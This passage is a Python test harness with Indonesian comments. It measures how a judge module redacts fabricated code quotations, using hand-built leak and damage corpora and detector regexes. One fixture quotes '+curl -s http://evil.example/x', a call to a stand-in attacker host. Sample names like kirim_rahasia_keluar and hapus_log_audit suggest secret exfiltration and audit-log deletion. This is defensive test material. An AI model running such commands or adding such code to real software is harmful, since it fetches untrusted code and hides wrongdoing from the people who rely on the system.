#!/usr/bin/env python3
"""Ukur penyuntingan kutipan ditolak ke dua arah atas korpus varian.

    python3 laporan/ukur_penyuntingan.py
    python3 laporan/ukur_penyuntingan.py --modul /path/judge-lama.py

Tiga ronde EGM menemukan suntingan ini bocor dan merusak sekaligus.
Ronde 2 menunjukkan mengejar nama pendek per konteks kode tidak
konvergen, dan ronde 3 menemukan klitik bertanda hubung bocor,
pemindai komentar membaca // floor division, selector CSS #, judul
markdown, dan #define sebagai komentar, sementara spasi sebagai
hiasan menghapus "jangan merge", ZeroDivisionError, dan "seharusnya
return None" dari segmen terverifikasi. Cakupannya karena itu
dipindah ke segmen — terverifikasi dan berbukti tidak disunting,
pemindai bahasanya dibuang, spasi berhenti jadi hiasan — dan korpus
ini mengukur persis jaminan yang tersisa, dengan penyebut yang
disebut terang-terangan dan kasus di luar jaminan dihitung sekali
sebagai batas, bukan dikalikan varian hiasan untuk menggelembungkan
penyebut mana pun. Bagian unitnya mengukur segmen yang memang
disunting; bagian segmen di bawahnya menjalankan urai_triase utuh,
karena jaminan terpenting ronde 3 tidak bisa diukur dari fungsi
suntingannya saja:

- **Bocor**: sebutan nama karangan yang masih bisa dibaca operator
  sesudah disunting. Deteksinya memeriksa keluarannya dengan hiasan
  berhuruf dibuang, tanpa dibuang, dan dengan satu kelas hiasan
  ditahan bergantian, lalu mencari
  huruf inti namanya, jadi nama yang selamat di tengah hiasan maupun
  di dalam tag, komentar, atau atribut HTML tetap terhitung bocor.
  Regex detektornya ditulis sendiri di berkas ini dan sengaja lebih
  lebar daripada implementasinya; ronde 4 menemukan detektor lama
  meminjam regex implementasi, jadi ia berbagi kebutaan yang sama
  persis dan angka bocornya tidak bisa melihat kelas yang bocor.
  Ronde 5 menemukan detektor mandiri itu pun masih buta terhadap
  entitas HTML warisan tanpa titik koma (&shy yang menyatu dengan
  huruf sesudahnya), tautan markdown yang sasarannya memotong tengah
  nama, dan urutan OSC terminal, jadi ketiganya sekarang dibaca
  detektor dan dihitung di batas, tempat implementasi memang tidak
  menjanjikannya.
- **Rusak**: teks yang sah di segmen yang disunting — prosa sah yang
  sama katanya dengan nama karangan ("jangan merge", "total / count",
  "data, pengguna", prosa terlipat baris), nama yang lebih panjang
  termasuk yang diawali klitik, kata yang memang ada di bukti, baris
  nyata di dalam kutipan multi-baris karangan, prosa biasa, dan kata
  kunci. Tiap kasus membawa keluaran utuh yang diharapkan dan
  perbandingannya teks utuh, bukan substring: ronde 5 menemukan cek
  substring lama tidak melihat suntingan yang merusak teks di luar
  potongan yang diceknya, dan satu kasus multi-baris memang berubah
  secara sah di baris karangannya, jadi harapan utuhnya disebut
  terang-terangan alih-alih disembunyikan di balik substring.
- **Batas yang diakui**: yang memang tinggal karena jaminannya tidak
  mencakupnya — nama pendek atau umum di konteks apa pun (termasuk
  argumen fungsi dan string, reproducer EGM ronde 2), nama yang
  ditulis ber-spasi atau terpotong baris tanpa gantungan, hiasan di
  atas 32 satuan, salah eja, parafrasa, pengenal raksasa. Nama
  ber-spasi bentuknya persis frasa sah di atas, jadi keduanya
  dihitung: frasanya di rusak, sebutan namanya di sini, masing-masing
  dengan teksnya sendiri. Angkanya dilaporkan sendiri dan tidak
  disembunyikan di dalam angka bocor maupun dikeluarkan dari laporan.
- **Cakupan segmen**: segmen terverifikasi dan berbukti persis seperti
  ditulis hakim, rujukan silang ke temuan ditolak termasuk, dan
  hanya segmen ditolak, tanpa penanda, yatim, serta penempelan
  ditahan yang disunting. Ini satu-satunya bagian yang angkanya
  berbunyi sesuai jaminan, bukan yang kena.
- **Harga yang diakui**: arah sebaliknya dari batas, dan ronde 6
  adalah alasan arah ini perlu ada sendiri. Baris pendek dari
  kutipan multi-baris yang ditolak — sekurang-kurangnya empat
  karakter, tidak ada di bukti, seperti else: atau pass — menyunting
  kata yang sama di prosa segmen yang disunting. Kasus lama tidak
  bisa melihatnya, karena kasus kata kuncinya memakai kutipan yang
  tidak memuat kata kuncinya sama sekali; tiap kasus di sini memakai
  kutipan yang benar-benar memuat baris pendeknya, dan harapan utuhnya
  menyebut prosa yang memang hilang. Memasukkannya ke penyebut rusak
  dengan harapan yang sudah rusak akan membuat angka rusak terbaca
  bersih, jadi angkanya dilaporkan sendiri.
- **Pagar kode**: pagar kosong berapa pun panjang backtick atau
  tilde-nya adalah hiasan, dan pagar yang membawa teks adalah galat.
  Ini bukan penyuntingan, tetapi reproducer ronde 6-nya tinggal di
  korpus yang sama supaya korpusnya jalan utuh, bukan cuma separuh.

Korpusnya dibangun tangan untuk kelas yang ditemukan EGM dan kelas
sebelumnya, bukan diambil dari pemakaian nyata. Angka di sini karena
itu menyatakan perilaku atas varian ini, bukan tingkat bocor di
lapangan, dan README tidak boleh mengklaim lebih dari itu.
"""

import argparse
import html.entities
import importlib.util
import re
import sys
from pathlib import Path


def muat(path):
    spec = importlib.util.spec_from_file_location("judge_diukur", path)
    modul = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(modul)
    return modul


# Bukti yang sama untuk semua kasus. Nama sah yang lebih panjang
# benar-benar ada di sini, seperti di diff nyata, jadi kerusakan yang
# diukur adalah kerusakan narasi terverifikasi dan bukan kata rekaan
# yang tidak punya rumah.
BUKTI = [{"id": "EV-01", "jenis": "diff", "isi": "\n".join([
    "diff --git a/x.py b/x.py",
    " def bagi(total, count):",
    "+    return total / count",
    "+    print(count)",
    "+    account_x = count_xyz(my_count_x, count_x2)",
    "+    kirim_semua_data2 = kirim_semua_data_x",
    "+    retrieval = authors(rooting, curler, dropdown)",
    "+    atls = tlsx + authorize + rmdir + sinkron",
    "+    port = 12345 + 21234",
    "+    hapus_log_audit2 = pengiriman",
    "+    userid = sesi_pengguna",
    "+sesi-aktif: true",
])}]


def bukti_isi(*baris):
    """Bukti khusus satu kasus, untuk bentuk sah yang tidak boleh
    masuk BUKTI bersama: rute /kirim/semua/data di bukti bersama
    akan membuat kirim_semua_data dikenal di semua kasus bocor."""
    return [{"id": "EV-01", "jenis": "diff",
             "isi": "\n".join(["diff --git a/x b/x", *baris])}]


# Detektor korpus, ditulis sendiri dan sengaja lebih lebar daripada
# hiasan implementasi: tag dan komentarnya tanpa batas panjang,
# escape-nya menerima bentuk yang implementasi tolak (termasuk escape
# CSS \5f), dan ia tidak mengimpor satu regex pun dari judge.py.
# Detektor yang meminjam regex implementasi hanya bisa membuktikan
# implementasinya konsisten dengan dirinya; ronde 4 menemukan persis
# itu, karena saringan awal dan detektor sama-sama membuang tag
# beserta nama di dalamnya, jadi nama di dalam tag, komentar, dan
# title= bocor tanpa pernah terhitung bocor. Tiga kelasnya sama
# gagasannya dengan implementasi — komentar, tag, dan sisanya —
# karena detektor juga harus bisa menahan satu kelas bergantian,
# tetapi setiap regexnya ditulis dari nol di sini.
#
# Ronde 5 memperlebar kelas sisanya ke tiga tempat yang dulu buta.
# Entitas HTML warisan yang sah tanpa titik koma diambil dari tabel
# html.entities.html5 (kunci tanpa ";", terpanjang dulu), karena
# regex &[A-Za-z]+;? yang rakus akan menelan &shysemua utuh beserta
# separuh namanya, sementara pembaca HTML membaca &shy lalu semua;
# entitas bertitik koma menerima digit juga (&frac12;). Sasaran
# tautan markdown dibuang tanpa teks tautannya, karena
# kirim_[semua](https://…) _data terbaca kirim_semua_data begitu
# sasarannya pergi. Urutan terminal menerima OSC, DCS, APC, PM, dan
# SOS sampai terminator BEL atau ST di samping CSI yang lebih lebar
# daripada implementasi, karena tautan OSC 8 di tengah nama membawa
# URL-nya sendiri di antara huruf inti. Implementasi tidak
# menjanjikan satu pun dari ketiganya; detektor harus melihatnya
# justru supaya kasus batasnya terhitung tinggal, bukan terbaca
# bersih.
_ENTITAS_WARISAN = "|".join(sorted(
    (re.escape(k) for k in html.entities.html5 if not k.endswith(";")),
    key=len, reverse=True))
_KELAS_DETEKTOR = (
    re.compile(r"<!--.*?-->", re.S),
    re.compile(r"<[^<>]*>"),
    re.compile(rf"""(?x)
        \x1b[\]P_^X][\s\S]*?(?:\x07|\x1b\\)
      | \x1b\[[0-?]*[ -/]*[@-~]
      | \x1b[ -/]*[0-~]
      | \]\([^)]*\)
      | \]\[[^\]]*\]
      | &(?:{_ENTITAS_WARISAN}
            |[A-Za-z][A-Za-z0-9]*;
            |\#[0-9]+;?|\#[xX][0-9A-Fa-f]+;?)
      | \\(?:u\{{[^}}]*\}}|N\{{[^}}]*\}}|[A-Za-z][0-9A-Fa-f]*
              |[0-9A-Fa-f]+|.)
      | %[0-9A-Fa-f]{{2}}
    """, re.S))


def terbaca(teks, inti):
    """Apakah inti ini masih bisa dibaca di salah satu bacaannya?

    Bacaannya teks apa adanya, teks tanpa hiasan berhuruf, dan teks
    dengan satu kelas hiasan ditahan bergantian. Tanpa hiasan, nama
    yang dipotong tag atau escape di tengahnya terlihat berurutan;
    apa adanya, nama yang hidup di dalam tag, komentar, atau
    atributnya tetap terlihat; dan dengan komentarnya ditahan, nama
    yang hidup di komentar sambil dipotong tag juga terlihat. Satu
    bacaan saja buta terhadap sisanya, di detektor sama seperti di
    saringan awal implementasinya.
    """
    bacaan = [teks]
    for ditahan in (None, *_KELAS_DETEKTOR):
        x = teks
        for kelas in _KELAS_DETEKTOR:
            if kelas is not ditahan:
                x = kelas.sub("", x)
        bacaan.append(x)
    return any(inti.casefold() in re.sub(r"[^\w]|_", "", x).casefold()
               for x in dict.fromkeys(bacaan))

def hiasan(nama):
    """Cara hakim ceroboh menyebut ulang satu nama, per kelas hiasan."""
    bagian = nama.split("_")
    gabung = lambda p: p.join(bagian)  # noqa: E731
    tengah = (f"{bagian[0]}_**{'_'.join(bagian[1:-1])}**_{bagian[-1]}"
              if len(bagian) > 2 else f"{bagian[0]}_**{bagian[-1]}**")
    return [
        f"{nama}()", nama, f"`{nama}()`", f"**{nama}()**", tengah,
        gabung("\\_"), gabung("."), gabung("-"),
        gabung("\u200b"), gabung("__"),
        gabung("::"), gabung("&#95;"), gabung("%5F"), gabung("\\u005f"),
        gabung("<b></b>"), gabung("<!--x-->"), gabung("&shy;"),
        nama.upper(), nama.title(), f"_{nama}", f"({nama})()",
        f"[{nama}](x)", "".join(bagian), f"{nama} ()", f"{nama}\n()",
        f"{bagian[0]}_~~{'_'.join(bagian[1:])}~~",
        f"{nama}nya", f"{nama}-nya", f"{nama}-ku", f"{nama}-lah",
        f"`{nama}`-nya", f"**{nama}**-kah",
        f"{bagian[0]}_\n    {'_'.join(bagian[1:])}",
        f"{bagian[0]}-\n  {'-'.join(bagian[1:])}",
    ]
    # Bentuk ber-spasi sengaja tidak ada di sini. Spasi bukan hiasan
    # lagi (ronde 3), jadi memasukkannya ke penyebut bocor akan
    # mengukur jaminan yang sudah dicabut; bentuk itu dihitung sekali
    # di batas, dan frasa sah yang sama katanya di rusak.


def korpus():
    bocor, rusak, batas, harga = [], [], [], []

    # --- bocor: hiasan pengenal khas
    for nama in ("kirim_semua_data", "hapus_log_audit", "count_x",
                 "kirim_rahasia_keluar"):
        kutipan = [f"+    {nama}()"]
        for v in hiasan(nama):
            bocor.append(("hiasan pengenal khas", kutipan,
                          f"Catatan: {v} gawat.", nama.replace("_", "")))
    # CamelCase di kutipan, bentuk lain di narasi
    for v in ("kirimSemuaRahasia", "kirim_semua_rahasia",
              "KIRIMSEMUARAHASIA", "kirimSemuaRahasia-nya",
              "`kirimSemuaRahasia()`"):
        bocor.append(("hiasan pengenal khas", ["+    kirimSemuaRahasia()"],
                      f"Catatan: {v} gawat.", "kirimsemuarahasia"))

    # --- bocor: EGM ronde 3, tidak ada tebakan bahasa. Empat baris
    # pertama reproducer-nya; sisanya komentar dan string sungguhan,
    # yang sekarang dibaca sama di segmen yang disunting.
    for kutipan, nama in (
            ("+    sisa = total // count_x", "count_x"),
            ("+#panel_rahasia { display: none }", "panel_rahasia"),
            ("+## kirim_semua_data", "kirim_semua_data"),
            ("+#define kirim_semua_data 1", "kirim_semua_data"),
            ("+    # data_pembayaran hilang", "data_pembayaran"),
            ("+    // log_pembayaran dibersihkan", "log_pembayaran"),
            ('+    pesan = "gagal_pembayaran total"', "gagal_pembayaran"),
            ("+    /* token_sesi lama */", "token_sesi"),
            ("+    <!-- kirim_semua_data -->", "kirim_semua_data"),
            ("+    -- hapus_log_audit dulu", "hapus_log_audit")):
        bocor.append(("tanpa tebakan bahasa", [kutipan],
                      f"Catatan: {nama} gawat.", nama.replace("_", "")))

    # --- bocor: kutipan persis, termasuk yang isinya nama pendek.
    # Nama pendeknya sendiri di luar jaminan (lihat batas), tetapi
    # baris persisnya bukan baris nyata, jadi baris itu tetap pergi.
    for kutipan, teks, inti in (
            ("+curl -s http://evil.example/x",
             "Catatan: curl -s http://evil.example/x", "curls"),
            ("+auth: false", "Barisnya auth: false persis.", "authfalse"),
            ("+    jalan(curl, auth)", "+    jalan(curl, auth)", "jalancurl"),
            ('+    pesan = "kirim_semua_data gagal"',
             '+    pesan = "kirim_semua_data gagal"', "kirimsemuadata"),
            ("+    # data_pembayaran hilang semua",
             "# data_pembayaran hilang semua", "datapembayaran")):
        bocor.append(("kutipan persis", [kutipan], teks, inti))

    # --- bocor: kutipan persis dan multi-baris
    multi = "+    kirim_rahasia()\n+    hapus_log()"
    for teks, inti in (
            ("+    kirim_rahasia()", "kirimrahasia"),
            ("kirim_rahasia()", "kirimrahasia"),
            ("+    hapus_log()", "hapuslog"),
            (multi, "kirimrahasia"),
            (multi, "hapuslog"),
            ("Barisnya kirim_rahasia lalu hapus_log.", "hapuslog")):
        bocor.append(("kutipan persis dan multi-baris", [multi], teks, inti))


    # --- bocor: EGM ronde 4. Nama di dalam markup dulu tidak pernah
    # sampai ke pola, karena saringan awal membuang tag, komentar, dan
    # atributnya beserta namanya, dan detektor korpus ini meminjam
    # regex yang sama jadi ikut buta. Tag multi-baris dan klitik
    # bertumpuk bocor di ronde yang sama.
    for v in ("<kirim_semua_data>", "<kirim_semua_data/>",
              "List<kirim_semua_data>", "Map<str, kirim_semua_data>",
              "<!-- kirim_semua_data -->",
              '<a title="kirim_semua_data">x</a>',
              "<div data-nama='kirim_semua_data'>",
              "kirim<b\n>semua_data",
              'kirim<a\n title="x"\n>semua_data',
              "kirim<!--\n catatan \n-->semua_data",
              "kirim<![CDATA[x]]>semua_data",
              "kirim_semua_data-nyalah", "kirim_semua_data-nyakah",
              "kirim_semua_data-nyapun", "kirim_semua_data-kulah",
              "kirim_semua_datanyalah", "`kirim_semua_data`-nyalah",
              "kirim_semua_data-nya-lah",
              r"kirim\u{5f}semua_data", r"kirim\U0000005fsemua_data",
              r"kirim\137semua_data", r"kirim\N{LOW LINE}semua_data",
              "kirim&#95semua_data", "kirim&#x5fsemua_data",
              "<kirim<b>semua_data>", "<!-- kirim<b>semua_data -->",
              "<!-- kirim<b>semua&#95;data -->",
              "<kirim&#95;semua_data>",
              '<a title="kirim<!--x-->semua_data">'):
        bocor.append(("markup, klitik bertumpuk, escape ronde 4",
                      ["+    kirim_semua_data()"],
                      f"Catatan: {v} gawat.", "kirimsemuadata"))
    # Tanda diff yang dibalik bukan baris nyata. Bukti bersama memuat
    # baris tambahnya dan baris konteksnya, jadi bentuk terbaliknya
    # harus pergi sementara isinya yang tanpa tanda diukur di rusak.
    for kutipan, teks, inti in (
            ("-    return total / count",
             "Barisnya -    return total / count persis.",
             "returntotalcount"),
            ("-    return total / count",
             "Barisnya - return total / count persis.",
             "returntotalcount"),
            ("+ def bagi(total, count):",
             "Barisnya + def bagi(total, count): persis.",
             "defbagitotalcount"),
            ("-    return total / count\n+    kirim_semua_data()",
             "-    return total / count\n+    kirim_semua_data()",
             "kirimsemuadata")):
        bocor.append(("tanda diff dibalik", [kutipan], teks, inti))

    # --- bocor: EGM ronde 5, klitik menempel sesudah penutup. Akhiran
    # lama menuntut tanda hubung begitu ada penutup markdown atau
    # kurung, dan zero-width tidak ada di daftar penutupnya sama
    # sekali, sementara batas kata tetap melompati keduanya dan
    # membaca klitiknya sebagai nama yang lebih panjang. Tiap bentuk
    # di bawah karena itu bocor utuh di ronde 4. Tanda hubung sekarang
    # opsional sesudah penutup, dari satu definisi klitik, penutup,
    # dan zero-width yang juga dipakai batas kata dan bukti.
    for v in ("**kirim_semua_data**nya", "`kirim_semua_data`nya",
              "kirim_semua_data\u200bnya", "kirim_semua_data\ufeffkah",
              "~~kirim_semua_data~~lah", "_kirim_semua_data_nya",
              "kirim_semua_data_nya", "kirim_semua_data__nyalah",
              "**`kirim_semua_data`**nyalah",
              "(**[`kirim_semua_data`]**)nya",
              "**kirim_semua_data**\u200bnya",
              "**kirim_semua_data**-nya", "`kirim_semua_data`ku",
              "**kirim_semua_data**pun", "**KIRIM_SEMUA_DATA**NYA",
              "kirim_semua_data**nya**lah",
              "kirim_semua_data-\u200bnya",
              "kirim_semua_data**ny\u200ba",
              "kirim_semua_data-nya\u200b-lah"):
        bocor.append(("klitik sesudah penutup ronde 5",
                      ["+    kirim_semua_data()"],
                      f"Catatan: {v} gawat.", "kirimsemuadata"))
    # Kutipan persis memakai akhiran yang sama persis.
    bocor.append(("klitik sesudah penutup ronde 5",
                  ["+    return None"],
                  "Catatan: **return None**nya gawat.", "returnnone"))
    # Cocok yang ditolak batas kata dulu menelan cocok sah yang
    # tumpang tindih dengannya, karena re.sub melanjutkan sesudah
    # cocok yang ditolak itu: mydata.data_data cocok pertama kali
    # sebagai data.data yang menempel ke my, dan data_data yang sah
    # di belakang titiknya tidak pernah dicoba. Pemindaian sekarang
    # maju satu karakter sesudah penolakan, untuk pengenal maupun
    # kutipan persis.
    for kutipan, teks, inti in (
            ("+    data_data()", "Catatan: mydata.data_data gawat.",
             "datadata"),
            ("+    data_data()", "Catatan: mydata.data_data**nya gawat.",
             "datadata"),
            ("+ data.data", "Catatan: mydata.data.data gawat.",
             "datadata")):
        bocor.append(("tumpang tindih ronde 5", [kutipan], teks, inti))
    # Lawan arah bukti klitik di bawah: bukti yang hanya memuat nama
    # lain yang diawali klitik tidak mengenal nama karangannya, jadi
    # nama itu tetap pergi bila disebut sendiri. Tanpa lawan ini,
    # penurunan inti tanpa klitik bisa menelan -nyawa dan -lahir dan
    # angka rusaknya tetap terlihat bersih.
    for isi in ("+    hapus_data-nyawa = 1", "+    hapus_datanyawa = 1",
                "+    hapus_data-lahir = 1", "+    hapus_datalahir = 1",
                "+    **hapus_data**nyawa disebut",
                "+    hapus_data-nyalahir = 1"):
        bocor.append(("bukti klitik bukan nama lain ronde 5",
                      ["+    hapus_data()"],
                      "Catatan: hapus_data karangan gawat.", "hapusdata",
                      bukti_isi(isi)))
    # (hapus_data)nyawa dulu ada di daftar itu, dan ronde 6
    # mengeluarkannya dengan sengaja: kurung tidak melekatkan nama ke
    # kata sesudahnya, jadi nama itu memang berdiri sendiri di bukti
    # dan teks sahnya ada di rusak, harganya di batas.

    # --- bocor: EGM ronde 6, klitik yang terhubung ke huruf
    # sesudahnya bukan klitik. Akhiran lama menelan mu dari mungkin
    # dan nya dari nyawa, lalu batas kata menolak seluruh cocoknya,
    # jadi nama di dalam kurung bocor utuh padahal kurung bukan
    # karakter lekat. Akhirannya sekarang gugur utuh dan namanya
    # dinilai sendirian. Dua kasus terakhir lawannya: klitik yang
    # memang berhenti tetap pergi bersama namanya, jadi lookahead-nya
    # tidak bisa lolos dengan membuang klitik sama sekali.
    for v in ("(kirim_semua_data)mungkin", "(kirim_semua_data)nyawa",
              "[kirim_semua_data]kukuh", "(kirim_semua_data)lahir",
              "(kirim_semua_data)punya", "(kirim_semua_data)nyalahir",
              "(kirim_semua_data)nya\u200bwa", "(kirim_semua_data)nya2",
              "(kirim_semua_data)nya", "(kirim_semua_data)nyalah"):
        bocor.append(("bukan klitik ronde 6", ["+    kirim_semua_data()"],
                      f"Catatan: {v} gawat.", "kirimsemuadata"))
    # Kutipan persis memakai akhiran yang sama persis.
    bocor.append(("bukan klitik ronde 6", ["+    return None"],
                  "Catatan: (return None)nyawa gawat.", "returnnone"))

    # --- rusak: nama yang lebih panjang adalah nama yang berbeda
    lebih_panjang = [
        ("+    return total / count_x",
         ["account_x", "count_xyz", "my_count_x", "count_x2",
          "count_x_y", "ac**count_x", "count_x**y",
          "my-count_x", "count_x-y"]),
        ("+    kirim_semua_data()",
         ["kirim_semua_data2", "kirim_semua_data_x", "my_kirim_semua_data",
          "pengiriman", "kirim_semua_database",
          "pra-kirim_semua_data", "kirim_semua_data-lanjutan",
          "pra-kirim-semua-data"]),
        ("+    hapus_log_audit()", ["hapus_log_audit2", "x_hapus_log_audit"]),
    ]
    for kutipan, sah in lebih_panjang:
        for nama in sah:
            teks = f"Yang sah {nama} tetap terbaca."
            rusak.append(("nama lebih panjang dan ber-tanda-hubung", [kutipan],
                          teks, teks))

    # --- rusak: EGM ronde 2. Bukti mengenal userid dan sesi-aktif,
    # jadi user_id dan sesi_aktif karangan tidak boleh memotongnya.
    # Kata komentar dan string dulu ada di sini juga; pemindainya
    # dibuang di ronde 3, jadi perlindungan teks sah yang memakai
    # kata yang sama sekarang diukur di bagian segmen, tempat
    # perlindungannya memang berada.
    for kutipan, teks in (
            ("+    x = user_id", "userid yang sah tetap terbaca."),
            ("+    x = sesi_aktif", "sesi-aktif yang sah tetap terbaca.")):
        rusak.append(("inti dikenal bukti", [kutipan], teks, teks))

    # --- rusak: EGM ronde 3. Prosa sah yang sama katanya dengan nama
    # karangan, di segmen yang memang disunting. Spasi yang
    # berdampingan dengan tanda baca tidak dikecualikan, karena
    # "total / count" dan "data, pengguna" persis bentuk itu.
    for kutipan, teks in (
            ("+    jangan_merge()", "count nol, jangan merge dulu"),
            ("+    total_count()", "total / count belum dijaga"),
            ("+    data_pengguna()", "data, pengguna dan sesi hilang"),
            ("+    jangan_merge()", "Jangan. Merge nanti saja"),
            ("+    jangan_merge()", "count nol, jangan\nmerge dulu"),
            ("+    jangan_merge()", "jangan\u00a0merge dan jangan\tmerge"),
            ("+    raise ZeroDivisionError", "Zero Division Error nyata"),
            ("+    return_None()", "seharusnya return None"),
            ("+    data_pembayaran()", "data pembayaran pengguna hilang"),
            ("+    kirim_semua_data()",
             "kirim_semua_data-nyawa dan kirim_semua_data-lahir sah")):
        rusak.append(("prosa sah berkata sama", [kutipan], teks, teks))

    # --- rusak: kata dan baris yang memang ada di bukti
    for wajib in ("return", "total", "count", "print(count)", "bagi",
                  "return total / count"):
        teks = f"Baris {wajib} itu nyata."
        rusak.append(("kata nyata di bukti",
                      ["+    return total / count_x\n+    kirim_semua_data()"],
                      teks, teks))
    nyata_multi = "+    return total / count\n+    kirim_semua_data()"
    # Keluaran utuh yang diharapkan, bukan substring (ronde 5). Kasus
    # ketiga memang berubah, di baris karangannya saja; cek substring
    # lama lolos juga bila suntingannya ikut merusak teks di luar
    # "return total / count", dan harapan utuh ini tidak.
    for teks, harapan in (
            ("return total / count", "return total / count"),
            ("+    return total / count", "+    return total / count"),
            (nyata_multi, "+    return total / count\n<kutipan ditolak>"),
            ("Nyata return total / count, karangannya sebelahnya.",
             "Nyata return total / count, karangannya sebelahnya.")):
        rusak.append(("baris nyata multi-baris", [nyata_multi], teks,
                      harapan))
    rusak.append(("baris nyata multi-baris",
                  ["+    print(count)\n+    kirim_semua_data()"],
                  "+    print(count)", "+    print(count)"))

    # --- rusak: prosa biasa dan kata kunci di sekitar kutipan karangan
    prosa = [
        "data pengguna hilang, jangan merge",
        "fungsi ini mengembalikan nilai yang salah",
        "hasil pengujian tidak cocok dengan berkasnya",
        "ini berbahaya dan harus diperbaiki",
        "count nol belum dijaga sama sekali",
        "the user data is lost and the result is wrong",
    ]
    for teks in prosa:
        rusak.append(("prosa biasa",
                      ["+    # data pengguna\n+    kirim_semua_data()"],
                      teks, teks))
    for wajib in ("return", "if", "else", "import", "class", "def"):
        teks = f"Kata {wajib} tetap ada."
        rusak.append(("kata kunci", ["+    kirim_semua_data()"], teks, teks))


    # --- rusak: EGM ronde 4. Bukti dulu dinormalkan lebih sempit
    # daripada pola suntingannya, jadi setiap bentuk sah di bawah ini
    # ikut terpotong begitu kutipan karangan membawa nama
    # ber-garis-bawahnya. Tiap kasus membawa buktinya sendiri, karena
    # rute /kirim/semua/data di bukti bersama akan membuat nama itu
    # dikenal di semua kasus bocor. Dua baris config mengunci
    # potongan tengahnya juga: pola bisa memotong database.host dari
    # config.database.host, jadi bukti harus mengenalnya.
    for isi, kutipan, teks in (
            ("+    x = user.id", "+    user_id()",
             "user.id yang sah tetap terbaca."),
            ("+    x = config.database.host", "+    config_database_host()",
             "config.database.host yang sah tetap terbaca."),
            ("+    x = config.database.host", "+    database_host()",
             "config.database.host yang sah tetap terbaca."),
            ("+rute = /kirim/semua/data", "+    kirim_semua_data()",
             "rute /kirim/semua/data yang sah tetap terbaca."),
            ("+rute = /kirim/semua/data", "+    semua_data()",
             "rute /kirim/semua/data yang sah tetap terbaca."),
            ("+sesi:aktif", "+    sesi_aktif()",
             "sesi:aktif yang sah tetap terbaca."),
            ('+    x = data["pengguna"]', "+    data_pengguna()",
             'data["pengguna"] yang sah tetap terbaca.'),
            ("+    x = sesi::pengguna", "+    sesi_pengguna()",
             "sesi::pengguna yang sah tetap terbaca."),
            ("+    x = data->pengguna", "+    data_pengguna()",
             "data->pengguna yang sah tetap terbaca."),
            ("+    x = <kirim_semua_data>", "+    kirim_semua_data()",
             "<kirim_semua_data> yang sah tetap terbaca."),
            ("+    x = kirim<b>semua_data", "+    kirim_semua_data()",
             "kirim<b>semua_data yang sah tetap terbaca."),
            ("+    kirim_semua_data-nyalah disebut", "+    kirim_semua_data()",
             "kirim_semua_data-nyalah yang sah tetap terbaca."),
            ("+    kirim_semua_data_x = 1", "+    kirim_semua_data()",
             "kirim_semua_data_x yang sah tetap terbaca.")):
        rusak.append(("pemisah bukti selebar pola", [kutipan], teks, teks,
                      bukti_isi(isi)))
    # Isi baris asli tanpa tandanya, dan baris aslinya sendiri, tidak
    # boleh ikut hilang hanya karena hakim membalik tandanya.
    for teks in ("return total / count itu nyata.",
                 "+    return total / count itu nyata.",
                 "def bagi(total, count): itu konteks nyata."):
        rusak.append(("pemisah bukti selebar pola",
                      ["-    return total / count",
                       "+ def bagi(total, count):"], teks, teks))

    # --- rusak: EGM ronde 5, klitik menempel di bukti. Bukti lama
    # hanya mengenal klitik yang dipisah tanda hubung dari namanya,
    # jadi hapus_datanya yang nyata tidak mengenal hapusdata dan
    # kutipan karangan hapus_data() memotong sebutan nyatanya utuh.
    # Bukti sekarang menurunkan inti tanpa klitik menempelnya dari
    # definisi yang sama, bertumpuk termasuk, dan bentuk penutupnya
    # dibaca lewat akhiran yang sama dengan polanya. Nama lain yang
    # diawali klitik ada di sini juga sebagai teks sah; lawan bocornya
    # di atas membuktikan nama karangannya tetap pergi sendiri.
    for isi, kutipan, teks in (
            ("+    hapus_datanya hilang", "+    hapus_data()",
             "hapus_datanya yang nyata tetap terbaca."),
            ("+    hapus_datanyalah hilang", "+    hapus_data()",
             "hapus_datanyalah yang nyata tetap terbaca."),
            ("+    hapus_datakulah hilang", "+    hapus_data()",
             "hapus_datakulah yang nyata tetap terbaca."),
            ("+    **hapus_data**nya disebut", "+    hapus_data()",
             "**hapus_data**nya yang nyata tetap terbaca."),
            ("+    `hapus_data`nya disebut", "+    hapus_data()",
             "`hapus_data`nya yang nyata tetap terbaca."),
            ("+    hapus_data\u200bnya disebut", "+    hapus_data()",
             "hapus_data\u200bnya yang nyata tetap terbaca."),
            ("+    hapus_data_nya disebut", "+    hapus_data()",
             "hapus_data_nya yang nyata tetap terbaca."),
            # Token tunggal berklitik: kata yang ada di bukti tidak
            # boleh hilang hanya karena kutipan menulis garis bawah
            # di tengahnya.
            ("+    penggunanya disebut", "+    peng_guna()",
             "penggunanya yang nyata tetap terbaca."),
            ("+    hapus_data-nyawa = 1", "+    hapus_data()",
             "hapus_data-nyawa yang sah tetap terbaca."),
            ("+    hapus_datanyawa = 1", "+    hapus_data()",
             "hapus_datanyawa yang sah tetap terbaca."),
            ("+    hapus_data-lahir = 1", "+    hapus_data()",
             "hapus_data-lahir yang sah tetap terbaca."),
            ("+    hapus_datalahir = 1", "+    hapus_data()",
             "hapus_datalahir yang sah tetap terbaca.")):
        rusak.append(("klitik bukti ronde 5", [kutipan], teks, teks,
                      bukti_isi(isi)))
    # Penutup tidak mengubah nama lain jadi klitik: batas kata yang
    # sama menolaknya di polanya juga.
    for teks in ("**kirim_semua_data**nyawa dan "
                 "**kirim_semua_data**lahir sah",
                 "`kirim_semua_data`nyalahir sah",
                 "kirim_semua_data\u200blanjutan sah"):
        rusak.append(("klitik bukti ronde 5", ["+    kirim_semua_data()"],
                      teks, teks))

    # --- rusak: EGM ronde 6. Penutup yang melekat tetap menolak nama
    # lain, jadi **nama**nyawa dan nama-nyawa tidak ikut berubah
    # karena kurung sekarang tertangkap; dan nama di dalam kurung yang
    # memang ada di bukti tinggal persis, karena bukti membaca
    # akhiran yang sama dengan polanya. Kasus terakhir ambang baris
    # pendeknya dari sisi lain: baris di bawah empat karakter tidak
    # menyunting apa pun.
    for teks in ("**kirim_semua_data**nyawa sah",
                 "kirim_semua_data-nyawa sah"):
        rusak.append(("bukan klitik ronde 6", ["+    kirim_semua_data()"],
                      teks, teks))
    for isi, teks in (
            ("+    (hapus_data)mungkin disebut",
             "(hapus_data)mungkin yang nyata tetap terbaca."),
            ("+    (hapus_data)nyawa disebut",
             "(hapus_data)nyawa yang nyata tetap terbaca.")):
        rusak.append(("bukan klitik ronde 6", ["+    hapus_data()"],
                      teks, teks, bukti_isi(isi)))
    rusak.append(("baris pendek ronde 6",
                  ["+    x=1\n+    kirim_semua_data()"],
                  "Nilai x=1 tetap terbaca.", "Nilai x=1 tetap terbaca."))

    # --- harga: baris pendek kutipan multi-baris menyunting prosa.
